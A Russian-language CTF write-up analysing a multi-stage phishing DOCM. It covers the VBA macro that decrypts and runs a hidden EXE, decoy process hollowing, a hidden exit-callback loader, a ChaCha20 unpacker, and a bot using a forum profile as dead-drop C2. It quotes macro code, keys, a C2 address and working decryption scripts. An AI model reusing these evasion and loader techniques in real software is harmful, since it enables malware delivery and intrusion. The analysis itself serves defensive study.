# Просто открыл документ

| | |
|---|---|
| **Платформа / Событие** | cybersec-fintech-2026 |
| **Категория** | Reverse-engineering |
| **Сложность** | hard |
| **Статус** | done |
| **Дата решения** | 06.12.2026 |
| **Ссылка на таск** | NOURL|

## TL;DR

Фишинговый DOCM с макросом-загрузчиком: сам пейлоад спрятан не в макросе, а в CustomXML-части документа (base64 + RC4). Макрос дропает инжектор, который громко и заметно делает process hollowing в svchost.exe - но это приманка, о которой вредонос сам сообщает в расшифрованной записке. Настоящая нагрузка - ChaCha20-упакованная DLL - запускается из инжектора через трюк с CRT exit-колбэком (у функции ноль перекрёстных ссылок в коде). DLL - бот с конфигом из XOR-обфусцированных строк, C2 которого - это "dead drop resolver": посты на реальном профиле codeby.net. Один маркер в постах через RC4 и LSB-стеганографию отдаёт адрес живого C2, второй через AES-256-CBC отдаёт флаг.

**Флаг:** `CTF365{c2_ch@1n_1n_thE_t@sk_@re_1nterEst}`

Цепочка в одну строку: `just_open_doc.zip` -> `Отчёт TrustUs за квартал 4.docm` -> `customXml/item1.xml` (RC4) -> `TrustUs_SecurityService.exe` -> фиктивный hollowing + записка -> скрытый лоадер `0x140011420` -> ChaCha20 -> `payload.dll` (конфиг в XOR-строках) -> профиль `zerros` на codeby.net -> `BRG_HEH_DAT###` (RC4 -> PNG -> LSB -> C2 `89.108.116.126:8104`) и `HRT_GB_STAGE##` (AES-256-CBC -> флаг).

## Recon

Легенда таска: сотрудник "просто открыл документ", SIEM зафиксировал открытие, машину изолировали, но через два дня на хосте видна активность APT. Дано: архив `just_open_doc.zip` с паролем `top_secret_and_not_infected` (пароль заявлен в условии) и подсказка, что флаг лежит в `CTF365{...}` с учётом регистра.

Название таска - "Rust Company" - про язык программирования не подсказка: инжектор собран MSVC (обычные пролог `push rbp` / stack cookie / int3-паддинг между функциями, таблица импортов только из KERNEL32). Это просто название компании в легенде.

## Steps

### 1. Распаковка

Внешний архив не запаролен, пароль нужен для вложенного. Смотрим содержимое (`unzip -l`, список без извлечения):

```bash
unzip -l just_open_doc.zip
```

```text
  Length      Date    Time    Name
---------  ---------- -----   ----
   437247  2026-11-03 03:15   Отчёт TrustUs за квартал 4.zip
```

Внутри ещё один архив. Извлекаем оба (`-P` передаёт пароль для вложенного):

```bash
unzip -o just_open_doc.zip -d stage0
unzip -P top_secret_and_not_infected -o "stage0/Отчёт TrustUs за квартал 4.zip" -d stage1
```

Получаем `Отчёт TrustUs за квартал 4.docm` (455948 байт). DOCM - это обычный zip (OPC-контейнер Word), поэтому дальше всё делаем без Word и без Windows.

### 2. Приманка и VBA-макрос

Смотрим состав контейнера и сразу фильтруем по тому, что интересно для реверса:

```bash
unzip -l "stage1/Отчёт TrustUs за квартал 4.docm" | grep -E "vbaProject|customXml"
```

```text
 15360  2026-11-03 02:57   word/vbaProject.bin
   277  2026-11-03 02:57   word/_rels/vbaProject.bin.rels
477084  2026-11-03 02:57   customXml/item1.xml
   339  2026-11-03 02:57   customXml/itemProps1.xml
   301  2026-11-03 02:57   customXml/_rels/item1.xml.rels
```

Пропорция подозрительная: XML-часть на 477 КБ для документа на 456 КБ - больше половины контейнера занимает какой-то XML. Это и есть спрятанный пейлоад, до него дойдём на шаге 3.

Текст приманки вытаскивается из `word/document.xml` обычным unzip: "ВНИМАНИЕ: ДОКУМЕНТ ЗАЩИЩЁН СИСТЕМОЙ ЗАЩИТЫ ДАННЫХ TRUSTUS SECUREDOC... Для расшифровки таблиц отчётности и верификации цифровой подписи нажмите Включить содержимое (Enable Content)". Документ сам объясняет пользователю, зачем включать макросы - классика.

Макрос дампим olevba (стандартный инструмент по VBA, ставится через `pip install oletools`):

```bash
olevba "stage1/Отчёт TrustUs за квартал 4.docm" > vba_dump.txt
```

![fig1-1.png](fig1-1.png)

Дальше код, а затем:

![table.png](table.png)

Код небольшой, ключевые функции:

```vba
Sub AutoOpen()
    On Error Resume Next
    InitiateVerification
End Sub

Public Sub InitiateVerification()
    ...
    xmlContent = FetchPayloadXml()          ' ищет CustomXMLPart
    b64Data = ExtractBase64(xmlContent)     ' вырезает содержимое тега ProtectedPayload
    encryptedBytes = DecodeBase64(b64Data)
    decryptedBytes = DecryptRC4("TrustUs_Docm_Secret_Key_2026!", encryptedBytes)
    DeployAndExecute decryptedBytes
End Sub
```

Логика по функциям:

- `FetchPayloadXml` перебирает `ActiveDocument.CustomXMLParts` и возвращает ту часть, где встречается маркер `schemas.trustusbank.ru`;
- `ExtractBase64` берёт текст между `>` и `</` после слова `ProtectedPayload` и вычищает переводы строк и пробелы;
- `DecryptRC4` - стандартный RC4, ключ вшит в исходник открытым текстом: `TrustUs_Docm_Secret_Key_2026!`;
- `DeployAndExecute` пишет байты в `%TEMP%\TrustUs_SecurityService.exe` и запускает через `WScript.Shell.Run` с нулевым окном.

olevba в хвосте сам подсвечивает IOC:

```text
|IOC       |TrustUs_SecurityService.exe |Executable file name |
|Suspicious|WScript.Shell               |May run an executable|
|AutoExec  |AutoOpen                    |Runs when the Word document is opened|
```

Важная деталь: в VBA нет ни шеллкода, ни обфускации - только декодирование base64, RC4 и запуск файла. Сигнатурам по макросу ловить нечего, вся "вредоносность" лежит в данных CustomXML.

### 3. CustomXML: достаём инжектор

Макрос сам указал, где лежит пейлоад. Смотрим начало `customXml/item1.xml` (флаг `-p` у unzip печатает файл из архива на stdout, без распаковки на диск):

```bash
unzip -p "stage1/Отчёт TrustUs за квартал 4.docm" customXml/item1.xml | head -15
```

```xml
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<b:FinancialReport xmlns:b="http://schemas.trustusbank.ru/reporting/2026">
    <b:Metadata>
        <b:DocumentId>TR-2026-Q4-AUDIT-9921</b:DocumentId>
        <b:Department>Corporate Security &amp; Internal Audit</b:Department>
        <b:Classification>CONFIDENTIAL // RESTRICTED</b:Classification>
    </b:Metadata>
    <b:ProtectedPayload encoding="base64" algorithm="rc4">
9BrLHcwGyTwXvGLrsFb8dw7pE1sl3KCKESjlLtxWG/wKF6aBe9fhaKFDqp4tqPptOQFVPtMnGdHa
...
```

Пространство имён `schemas.trustusbank.ru` - тот самый маркер, по которому макрос находит часть, и блок `<b:ProtectedPayload>` с 476 КБ base64. Расшифровываем ровно тем, что делает макрос: вырезать base64 -> декодировать -> RC4 с ключом из исходника (RC4 симметричен, шифрование и расшифровка - одна операция):

```python
import re, zipfile, base64
from Crypto.Cipher import ARC4

z = zipfile.ZipFile("stage1/Отчёт TrustUs за квартал 4.docm")
xml = z.read("customXml/item1.xml").decode()
b64 = re.search(r'<b:ProtectedPayload[^>]*>(.*?)</b:ProtectedPayload>', xml, re.S).group(1)
exe = ARC4.new(b"TrustUs_Docm_Secret_Key_2026!").encrypt(base64.b64decode("".join(b64.split())))
open("stage2.exe", "wb").write(exe)
print(len(exe), exe[:2])
```

```text
352768 b'MZ'
```

На выходе PE x64 (352768 байт) - это и есть `%TEMP%\TrustUs_SecurityService.exe`. Дальше открываем его в Ghidra (или IDA): Analyze, дефолтные настройки достаточны.

### 4. Инжектор: фиктивный process hollowing

Первым делом смотрим импорты - они честно рассказывают, чем занимается процесс:

```bash
objdump -x stage2.exe | grep -A20 "KERNEL32"
```

Среди обычной CRT-обвязки виден набор для инъекции: `CreateProcessA`, `VirtualAllocEx`, `WriteProcessMemory`, `GetThreadContext`, `SetThreadContext`, `ResumeThread`.

Точка входа - CRT-старт, через `__scrt_common_main` управление доходит до `WinMain 0x1400012F0` (в Ghidra цепочка видна в Symbol Tree). Дизассемблированный `WinMain` в переводе на WinAPI:

```asm
0x140001319  mov edx, 0x104                  ; размер буфера
0x140001325  call GetSystemDirectoryA        ; C:\Windows\System32
0x140001338  call 0x1400011d0                ; дописывает "\svchost.exe" посимвольно
0x140001505  mov dword ptr [rsp+0x28], 0x8000004 ; CREATE_SUSPENDED | CREATE_NO_WINDOW
0x14000152e  call CreateProcessA
0x140001548  mov dword ptr [rsp+0x20], 0x40  ; PAGE_EXECUTE_READWRITE
0x140001550  mov r8d, 0x190                  ; размер аллокации 0x190 байт
0x140001556  call VirtualAllocEx
0x140001585  lea r8, [rip + 0x18404]         ; источник шеллкода: 0x140019990 (.rdata)
0x14000158f  call WriteProcessMemory
0x1400015c7  mov qword ptr [rbp+0x138], rbx  ; ctx.Rip = адрес шеллкода
0x1400015ce  call SetThreadContext
0x1400015d8  call ResumeThread
```

Запускается suspended-копия легитимного `svchost.exe` из System32, в неё пишется 0x190 байт шеллкода из `.rdata:0x140019990`, `Rip` потока указывает на него, поток запускается. Учебниковый process hollowing.

Самое интересное - внутри шеллкода: в Ghidra переходим по адресу `0x140019990` (адрес взят из `lea r8` выше). Первые инструкции - декодер:

```asm
0x140019990  sub      rsp, 0x28
0x140019994  lea      rsi, [rip + 0x4b]      ; данные за кодом: 0x1400199e6
0x14001999b  mov      rcx, 0x13a             ; длина блока 314 байт
0x1400199a5  xor      byte ptr [rsi + rbx], 0x5c   ; XOR с константой 0x5C
0x1400199af  jne      0x1400199a5
```

Дальше в шеллкоде - обход PEB (`gs:[0x60]`) и `pause; jmp` на самого себя: внедрённый код после декодера ничего не делает. Расшифровываем блок данных по найденным константам (смещение `0x1400199e6`, длина `0x13a`, ключ `0x5C`); адрес rva переводим в файловый офсет через pefile (`pip install pefile`) - то же самое можно сделать в Ghidra: выделить байты по `0x1400199e6`, Copy Byte Listing и XOR в питоне:

```python
import pefile
pe = pefile.PE("stage2.exe")
exe = open("stage2.exe", "rb").read()
off = pe.get_offset_from_rva(0x199E6)
print(bytes(c ^ 0x5C for c in exe[off:off + 0x13A]).decode("cp1251"))
```

```text
=== APT-TrustUs Operation Note ===
Congratulations on unpacking this process!
Unfortunately for DFIR, this hollowing is merely a distraction.
The actual threat actor payload never left the injector.
Look closely at what happens when the parent process is about to say goodbye...
=================================
```

![fig2.png](fig2.png)

Записка написана "от имени" оператора APT и прямо подсказывает дальнейший путь: hollowing - дымовая завеса, нагрузка не покидала инжектор, смотреть надо на то, что происходит при завершении процесса.

### 5. Скрытый лоадер: ноль xref'ов

`WinMain` заканчивается на `return 0` - больше он ничего не вызывает. Значит, в exe есть код, который запускается мимо `WinMain`. Ищем руками:

1. В Ghidra открываем окно Function List - там кроме очевидных функций висит большая функция `0x140011420` (конец `0x140011d78`), в которую никто не заходит. Проверяем: `References to 0x140011420` (Ctrl+Shift+F) - пусто.
2. Раз ссылок из кода нет, ищем адрес в данных: `Search > Memory`, hex-строка `2014114001000000` (адрес `0x140011420` в little-endian). Один хит: qword по адресу `0x1400122c0` в `.rdata`.
3. Смотрим, кто использует эту ячейку: `References to 0x1400122c0` - читается CRT-стартапом.

Рядом с найденным qword лежит таблица указателей, а сам указатель ведёт на "thunk" в самом начале `.text`:

```asm
0x140001000  lea      rcx, [rip + 0x10419]   ; rcx = 0x140011420 (скрытый лоадер)
0x140001007  jmp      0x140001ca0            ; хелпер CRT

.rdata:0x122B8:  0x0000000140001df0
.rdata:0x122C0:  0x0000000140001000   <- указатель на thunk
.rdata:0x122C8:  0x0000000000000000
```

Механизм: таблица в `.rdata` - это CRT-таблица колбэков, которую стартап (`0x140001d20`) обходит при запуске и при завершении процесса. Хелпер `0x140001ca0` - регистратор в духе `_register_thread_local_exe_atexit_callback`: сам CRT тем же вызовом (`lea rcx, [rip+0x88c]; call 0x140001ca0` на `0x140001d5d`) регистрирует свой колбэк. Наш thunk `0x140001000` вписан в таблицу указателем, при завершении инжектора после `WinMain` он вызывается и передаёт управление скрытому лоадеру `0x140011420`.

Это ровно то, о чём предупреждала записка: "смотрите, что происходит, когда родительский процесс прощается". Классический обход для реверера, идущего по перекрёстным ссылкам от `main`: у лоадера ноль xref'ов, вся ссылка живёт в данных.

![fig3.png](fig3.png)

Голова лоадера - анти-отладка через PEB:

```asm
0x14001144a  mov      rax, qword ptr gs:[0x60]     ; PEB
0x140011458  cmp      byte ptr [rax + 2], 0        ; BeingDebugged
0x14001145e  mov      eax, dword ptr [rax + 0xbc]  ; NtGlobalFlag
0x140011464  and      eax, 0x70
0x140011469  jne      0x140011474                  ; чисто -> продолжаем
0x14001146d  call     qword ptr [rip + 0xbcd]      ; ExitProcess(0)
```

Под отладчиком процесс молча завершается. Дальше начинается распаковка.

### 6. ChaCha20-распаковка payload DLL

Внутри лоадера видно сборку структуры из четырёх характерных imm32:

```asm
0x1400114e7  mov      dword ptr [rsp + 0x38], 0x61707865   ; 'expa'
0x1400114ef  mov      dword ptr [rsp + 0x3c], 0x3320646e   ; 'nd 3'
0x1400114f7  mov      dword ptr [rsp + 0x40], 0x79622d32   ; '2-by'
0x1400114ff  mov      dword ptr [rsp + 0x44], 0x6b206574   ; 'te k'
```

Это константы состояния ChaCha20 - "expand 32-byte k". Строки в файле не будет: imm32 разбросаны по отдельным инструкциям, поэтому поиск по тексту "expand 32-byte k" ничего не находит - искать надо именно четвёрку dword-констант.

(скрин fig4.png: Ghidra - блок сборки state ChaCha20 в лоадере с imm32 'expa'/'nd 3'/'2-by'/'te k' и загрузка ключа/nonce из .rdata)

![fig4.png](fig4.png)

Рядом - загрузка остальных частей состояния:

```asm
0x1400114c5  movsd    xmm2, qword ptr [rip + 0x8673]   -> .rdata:0x140019B40  (nonce, 8 байт)
0x1400114cd  movups   xmm3, xmmword ptr [rip + 0x865c] -> .rdata:0x140019B30  (ключ, слова 4-7)
0x1400114d4  movups   xmm4, xmmword ptr [rip + 0x8645] -> .rdata:0x140019B20  (ключ, слова 0-3)
0x140011517  mov      dword ptr [rbp - 0x20], eax      ; счётчик = 1
0x14001151f  mov      eax, dword ptr [rip + 0x8623]    -> .rdata:0x140019B48  (слово 15)
0x1400119b4  lea      rax, [rip + 0x8195]              -> .rdata:0x140019B50  (зашифрованный блоб)
```

Размер расшифровки виден в соседнем вызове: `mov r8d, 0x37e00` (228864 байта).

Раскладка состояния НЕСТАНДАРТНАЯ относительно RFC 7539: счётчик в слове 12 стартует с 1, nonce (8 байт) занимает слова 13-14, а слово 15 - отдельная константа `0x2964e836`. Из-за этого pycryptodome и готовые декрипторы дают мусор - блочную функцию пишем руками:

```python
import pefile, struct
pe = pefile.PE("stage2.exe")
exe = open("stage2.exe", "rb").read()
at = lambda rva, n: exe[pe.get_offset_from_rva(rva):][:n]

rotl = lambda v, n: ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF
def qr(s, a, b, c, d):
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] = rotl(s[d] ^ s[a], 16)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] = rotl(s[b] ^ s[c], 12)
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] = rotl(s[d] ^ s[a], 8)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] = rotl(s[b] ^ s[c], 7)

def block(st):
    x = list(st)
    for _ in range(10):
        for a, b, c, d in ((0,4,8,12),(1,5,9,13),(2,6,10,14),(3,7,11,15),
                           (0,5,10,15),(1,6,11,12),(2,7,8,13),(3,4,9,14)):
            qr(x, a, b, c, d)
    return struct.pack('<16I', *[(x[i] + st[i]) & 0xFFFFFFFF for i in range(16)])

key, nonce = at(0x19B20, 32), at(0x19B40, 8)
w15 = struct.unpack('<I', at(0x19B48, 4))[0]
blob = at(0x19B50, 0x37E00)
kw = list(struct.unpack('<8I', key)); nlo, nhi = struct.unpack('<2I', nonce)
out = bytearray()
for ctr in range(1, len(blob) // 64 + 2):
    st = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574] + kw + [ctr, nlo, nhi, w15]
    out += bytes(a ^ b for a, b in zip(blob[(ctr-1)*64 : ctr*64], block(st)))
dll = bytes(out[:len(blob)])
open("payload.dll", "wb").write(dll)
print(dll[:2], len(dll))
```

```text
b'MZ' 228864
```

Проверка правильности раскладки - по факту: со счётчиком с 1 и word15 на месте получается валидный MZ. Если убрать word15 или стартовать счётчик с 0 - на выходе мусор. У DLL один экспорт - `Run`: лоадер вручную мапит секции, разрешает импорты через `LoadLibraryA/GetProcAddress` (оба в импортах инжектора) и вызывает `Run`.

### 7. Конфиг бота: строки, которых нет в файле

`strings payload.dll` почти ничего не даёт. Смотрим декодер строк, который часто вызывается из кода (например, из функции по адресу `0x180008290`):

```asm
0x1800082bb  movzx    r8d, byte ptr [rcx]
0x1800082bf  xor      r8b, 0xa7
0x1800082d3  movzx    eax, byte ptr [rcx + 1]
0x1800082d7  xor      al, 0xae
0x1800082ea  movzx    eax, byte ptr [rcx + 2]
0x1800082ee  xor      al, 0xb5
```

Ключи 0xa7, 0xae, 0xb5, 0xbc - арифметическая прогрессия с шагом 7. Схема обфускации: `out[i] = in[i] ^ ((0xA7 + 7*i) & 0xFF)`. Сами шифротексты лежат не в секции данных, а в коде: imm32-массивы, которые функции собирают на стеке последовательными `mov dword ptr [rsp+X], imm32`. В файле байты одной строки не идут подряд (между ними опкоды mov), поэтому strings их не видит.

Ручной пример: функция `0x180003a70` собирает на стеке два буфера и зовёт декодер `0x180004190`. Копируем imm32 прямо из дизасма:

```asm
0x180003aad  mov      dword ptr [rsp + 0x40], 0xe3f2fce5
0x180003ab5  mov      dword ptr [rsp + 0x44], 0x87998f8b
0x180003abd  mov      dword ptr [rsp + 0x48], 0xd7b9a79b
0x180003ac5  mov      word ptr [rsp + 0x4c], 0x21d8
0x180003acc  mov      byte ptr [rsp + 0x4e], 9
0x180003ada  call     0x180004190     ; декодер
```

Склеиваем значения little-endian и XOR-им по формуле:

```python
import struct
b = struct.pack('<IIIHB', 0xe3f2fce5, 0x87998f8b, 0xd7b9a79b, 0x21d8, 9)
print(bytes(c ^ ((0xA7 + 7*i) & 0xFF) for i, c in enumerate(b)))
```

```text
b'BRG_HEH_DAT###\x00'
```

Это маркер парсинга dead drop - их в конфиге два (`BRG_HEH_DAT###`/`###BRG_HEH_DAT` и `HRT_GB_STAGE##`/`##HRT_GB_STAGE`), запомним их для шага 8. Остальные ~20 сборок строк декодируются так же по кругу (полный вытащенный конфиг - в артефакте `solve.py`, шаг 5):

- проверки окружения: `HOST-FIN01`, `corp\user`, `Windows 10 Enterprise x64 (Build 19045)` - бот сверяет имя хоста, пользователя и версию ОС;
- HTTP-обвязка: `User-Agent: TrustUsClient/1.0`, `Authorization: Bearer `, `POST`;
- C2 (dead drop): `https://codeby.net/members/zerros.210797/#about` - профиль на живом форуме;
- эндпоинты бэкенда: `/api/register`, `/api/auth`, `/api/commands`, `/api/result` с JSON вида `{"bot_id":"...","gtag":"..."}`;
- hex-значения: `584453851f29430a...` (64 hex), `bf175d559b2d89c7...` (64 hex), `2a51050c3f8814c0...` (32 hex) - ключи и IV;
- RC4-ключ dead drop: `TrustUs_DeadDrop_RC4_Secret_2026!`;
- ответы бота: `{"cmd":"0x42","data":{"status":"error","error":"ERR_DD_EMPTY"}}`, `{"cmd":"0x99","data":{"status":"terminated"}}` и т.п.

`0x42` - команда Dead Drop: бот идёт на URL профиля и выдирает из страницы два маркера. Периодичность опроса видна в диспетчере потоков: `mov ecx, 0x3e8` (1000) перед вызовом Sleep - раз в секунду.

### 8. Dead drop: профиль на codeby.net

Открываем `https://codeby.net/members/zerros.210797/` - обычный профиль участника с постами на "стене". В постах видны блоки с техногенным видом:

```text
###SSIKN_CCALIBB###37534b47d7f3d4fb7a3f91c208e45b1d9c402a7e63f18d05###SSIKN_CCALIBB###
[SIKN_CALIB_V2]sbmqT7PgPiByQycuAWHVGSAJht8ERUhZGtaUlWG25a3buHgdvapsJ5dqvJoERU...[/SIKN_CALIB_V2]
BRG_HEH_DAT###1a2cb749d7269b5a...b005e8###BRG_HEH_DAT
HRT_GB_STAGE##1398bf1168ae35f5f799ea5bc841c704...9##HRT_GB_STAGE
R2GUL@RBYT2S###89AB895FB9412EEC...E1###R2GUL@RBYT2S
BEGIN$$$5ea3a4888b46e71cde64c539093c8f6d...$$$END
```

![fig5.png](fig5.png)

В профиле шесть постов с разными маркерами, но бота по конфигу интересуют ровно два: `BRG_HEH_DAT###` и `HRT_GB_STAGE##`. Остальные (`SSIKN_CCALIBB`, `SIKN_CALIB_V2`, `R2GUL@RBYT2S`, `BEGIN$$$`) - приманки для аналитиков, полезной нагрузки в них нет. Порядок важен: сначала конфиг из DLL, потом поиск постов по точным маркерам - иначе уйдёшь время расшифровывать пустышки.

Хекс достаём curl-ом прямо из HTML (форум отдаёт посты без JS). Переводы строк внутри хекса убираем `tr`, значения кладём в переменные для следующих шагов:

```bash
curl -s 'https://codeby.net/members/zerros.210797/' -o profile.html
BRG=$(tr -d ' \n' < profile.html | grep -oP 'BRG_HEH_DAT###\K.*?(?=###BRG_HEH_DAT)')
HRT=$(tr -d ' \n' < profile.html | grep -oP 'HRT_GB_STAGE##\K.*?(?=##HRT_GB_STAGE)')
echo ${#BRG} ${#HRT}
```

```text
1204 96
```

1204 hex-символа = 602 байта и 96 hex = 48 байт. Посты живые на момент решения; на случай их удаления снимок hex зашит в `solve.py` (режим `--offline`).

### 9. Маркер 1 (BRG): RC4 -> PNG -> LSB -> адрес C2

Первый маркер - RC4-шифротекст PNG-иконки. Расшифровываем конфиговым ключом:

```python
import os
from Crypto.Cipher import ARC4
png = ARC4.new(b"TrustUs_DeadDrop_RC4_Secret_2026!").encrypt(bytes.fromhex(os.environ["BRG"]))
open("dead_drop_c2_icon.png", "wb").write(png)
print(png[:8], len(png))
```

```text
b'\x89PNG\r\n\x1a\n' 602
```

На выходе валидный PNG 16x16 - иконка. Дальше LSB-стеганография. Формат восстановлен перебором на маленькой иконке (16x16 = 768 бит, вариантов немного): биты берутся по младшему биту каналов G, B, R каждого пикселя, собираются MSB-first по 8 в байт; первые 4 байта - длина нагрузки, big-endian, затем сама нагрузка:

```python
from PIL import Image
import io
img = Image.open(io.BytesIO(png)).convert("RGB")
bits = "".join(format(c & 1, "b") for p in img.getdata() for c in (p[1], p[2], p[0]))
by = bytearray(int(bits[i:i+8], 2) for i in range(0, len(bits) - 7, 8))
ln = int.from_bytes(by[:4], "big")
print(ln, bytes(by[4:4+ln]).decode())
```

```text
19 89.108.116.126:8104
```

Длина 19 - ровно длина строки `89.108.116.126:8104`. Это и есть настоящий адрес C2, спрятанный в иконке: команды бот получает через посты на форуме, а живой канал - на этом IP. В конфиге его нет и в трафике он не светится до активации: только внутри PNG внутри hex внутри поста на стороннем сайте.

### 10. Маркер 2 (HRT): AES-256-CBC -> флаг

Второй маркер - 48 байт шифротекста. Из конфига берём AES-ключ `bf175d559b2d89c719884c3db7dba5da2f3919f6e33e8f2dc509d4e60636958e` и IV `2a51050c3f8814c0ef0bf0aad99e5337`. Из двух 64-hex ключей в конфиге AES-ключ определяется тем, что именно с ним расшифровка даёт корректный PKCS7-паддинг и читаемый текст:

```python
import os
from Crypto.Cipher import AES
key = bytes.fromhex("bf175d559b2d89c719884c3db7dba5da2f3919f6e33e8f2dc509d4e60636958e")
iv  = bytes.fromhex("2a51050c3f8814c0ef0bf0aad99e5337")
dec = AES.new(key, AES.MODE_CBC, iv).decrypt(bytes.fromhex(os.environ["HRT"]))
print(dec[:-dec[-1]].decode())
```

```text
CTF365{c2_ch@1n_1n_thE_t@sk_@re_1nterEst}
```

Паддинг PKCS7 корректный (7 байт по значению 0x07) - ключ и IV верные.

![fig6.png](fig6.png)

## Why it works

Ментальная модель: **чему именно доверяли разработчики вредоноса и защитники**. Команды воспроизводит любой, понимание - нет.

**1. Word и пользователь доверяют содержимому документа.** Пейлоад лежит в CustomXML-части OPC-контейнера - это просто данные рядом с документом, Word их не исполняет и антивирусы проверяют реже, чем `vbaProject.bin`. Макрос - 100 строк чистого VBA: найти часть по маркеру namespace, base64, RC4, записать файл, запустить. Сигнатурам в макросе ловить нечего: и RC4, и ключ, и имя файла вшиты открытым текстом. Единственная защита - не дать пользователю нажать "Включить содержимое", на что документ прямо и подводит своей легендой про "систему защиты TRUSTUS SECUREDOC".

**2. DFIR доверяет первой находке.** Hollowing в svchost.exe - самый громкий и узнаваемый приём, на него у EDR и аналитика уйдёт всё внимание. Внедрённый код честно доигрывает сцену (расшифровывает записку, показывает её тому, кто дизасмил шеллкод) и замирает в `pause; jmp self`. Настоящая нагрузка в этот момент ещё не запущена: она активируется, когда инжектор завершается, через CRT-таблицу колбэков. Класс bypass - "детект сработал на приманку и закрыл инцидент".

**3. Реверер доверяет перекрёстным ссылкам.** У лоадера `0x140011420` ноль xref'ов из кода: единственный путь к нему - qword-указатель в таблице `.rdata` и thunk `lea rcx, [target]; jmp helper` в самом начале `.text`. Автоматика типа "кто вызывает эту функцию" в Ghidra/IDA молчит, если не проверять таблицы указателей в данных: вызов живёт не в потоке управления, а в данных.

**4. Статический анализ доверяет секции .data.** У payload DLL нет ни одной строки в данных - весь конфиг (URL, ключи, маркеры, эндпоинты, JSON) собран imm32 в mov-ах и декодируется на стеке ключом `(0xA7 + 7*i) mod 256`. strings/YARA по строкам пусты; сигнатуру надо строить по коду декодера - последовательности `xor r8b, 0xa7; xor al, 0xae; ...` или по mov-константам ChaCha20.

**5. Криптоаналитик доверяет стандартным раскладкам.** ChaCha20 распознан по четвёрке `expa/nd 3/2-by/te k`, но раскладка состояния нестандартная: счётчик с 1, nonce в словах 13-14, word15 - отдельная константа. Готовые библиотеки дают мусор, и без ручной блочной функции блоб не распаковывается. Та же история с LSB: длина big-endian, а не little-endian, и каналы G,B,R, а не R,G,B - на иконке 16x16 любая ошибка даёт мусор, но перебор всех вариантов занимает минуту.

**6. Сетевой мониторинг доверяет легитимным доменам.** Dead drop resolver - это HTTPS к реальному форуму codeby.net: валидный TLS, нормальный SNI, период опроса около секунды. В потоке это неотличимо от человека, читающего форум. Настоящий C2 (`89.108.116.126:8104`) спрятан третьим слоем (hex в посте -> RC4 -> PNG -> LSB) и не появляется ни в конфиге, ни в трафике до момента активации. Класс по ATT&CK: T1102.001 Dead Drop Resolver в связке с T1027.003 Steganography.

**7. Маркеры-приманки.** В профиле шесть постов с "техномарками". Аналитик, не сверивший формат маркера с конфигом бота, уйдёт расшифровывать ложные блобы. Правильный порядок - конфиг из DLL, потом точный поиск постов.

## Defense

Как закрыть каждый слой (конкретные механизмы, а не "запретить макросы").

1. **Офисные макросы как точка входа.** Политика "макросы из интернета запрещены" (Mark of the Web + блокировка VBA включена в Office по умолчанию с 2022), ASR-правило "Block Win32 API calls from Office macros", запрет запуска исполняемых файлов из `%TEMP%` (WDAC/AppLocker). Отдельно: мониторить большие customXml-части в DOCM - base64 на 476 КБ в декоративном XML это аномалия сама по себе.

2. **Поведение процесса.** Связка `CreateProcessA(CREATE_SUSPENDED)` на системный бинарник + `VirtualAllocEx(PAGE_EXECUTE_READWRITE)` + `WriteProcessMemory` + `SetThreadContext` - базовый hollowing-детект, он есть везде. Но главный урок таска другой: инцидент нельзя закрывать по факту срабатывания hollowing-детекта. Нужен второй алерт - на активность при завершении процесса: регистрация exit-колбэков CRT (указатели на функции в .rdata-таблицах) и появление работы с PE-заголовками после WinMain. Запись исполняемого файла в `%TEMP%` от имени Word - отдельный детект с приоритетом выше среднего.

3. **Контент фишингового документа.** Текст приманки ("нажмите Включить содержимое для расшифровки") - детектируемый паттерн для почтового шлюза и песочницы: эмуляция открытия с включёнными макросами дала бы дроп `TrustUs_SecurityService.exe` из `%TEMP%` за секунды.

4. **Сетевой периметр.** Dead drop на легитимном форуме не блокируется списками доменов - закрывается поведенчески: регулярный опрос одного и того же URL с фиксированным периодом, отсутствие в истории браузера, запросы из процесса с ненормальным User-Agent. Плюс egress-политика: рабочие машины не должны иметь прямого доступа к форумам и соцсетям - это стандартная защита и от деаддропов, и от теста "а вдруг у нас уже сидит бот".

5. **Гигиена публикации.** Dead drop работает только пока профиль доступен: ротация/удаление подозрительных постов, жалобы на профиль, мониторинг упоминаний инфраструктурных маркеров (`BRG_HEH_DAT`, `HRT_GB_STAGE`) - содержание деаддропа не секрет для тех, кто знает формат, поэтому его нужно лечить как компрометацию.

## Artifacts

- `solve.py` - полное решение одной командой: `pip install pycryptodome pillow; python3 solve.py --zip just_open_doc.zip` (режим `--offline` использует зашитый снимок dead drop, если посты профиля недоступны). Шаги совпадают с райтапом один в один.
- `TrustUs_SecurityService_stage2.exe` - инжектор, расшифрованный из CustomXML (md5 `def4ae0f2e1ae39295f6a1b183fd4459`).
- `TrustUs_payload_decrypted.dll` - payload DLL после ChaCha20 (md5 `f03a6fe7a86f7bd7a429eeb032e742a4`).
- `dead_drop_c2_icon.png` - иконка 16x16 из dead drop, LSB содержит адрес C2 (md5 `1d1867380cca493e1616178c711e8a5d`).
- `EXPLANATION.md` - теория по классам: malicious document, hollowing-дистракция, скрытые exit-колбэки, ChaCha20-пакер, dead drop resolver, стеганография.
- Скрины `fig1.png` ... `fig6.png` - места съёма помечены в тексте: вывод olevba (шаг 2), записка Operation Note (шаг 4), Ghidra: лоадер и таблица .rdata (шаг 5), Ghidra: сборка state ChaCha20 (шаг 6), профиль zerros с маркерами (шаг 8), терминал с C2 и флагом (шаг 10).

Вывод прогона PoC:

```console
$ python3 solve.py --zip just_open_doc.zip
[1/8] Отчёт TrustUs за квартал 4.docm: 455948 байт (пароль top_secret_and_not_infected)
[2/8] ProtectedPayload: 476548 байт base64 -> RC4(TrustUs_Docm_Secret_Key_2026!) -> MZ, 352768 байт
[3/8] шеллкод 0x190 байт @ .rdata:0x19990, XOR 0x5C -> записка Operation Note
[4/8] key @0x19b20, nonce @0x19b40, word15 @0x19b48 = 0x2964e836
[4/8] блоб @0x19b50 (0x37e00 байт) -> payload DLL 228864 байт, MZ
[5/8] конфиг: C2 (dead drop) https://codeby.net/members/zerros.210797/#about, маркеры BRG_HEH_DAT### / HRT_GB_STAGE##
[6/8] профиль: маркеры найдены в живом HTML
[7/8] RC4 -> PNG 16x16, LSB: длина 19 -> 89.108.116.126:8104
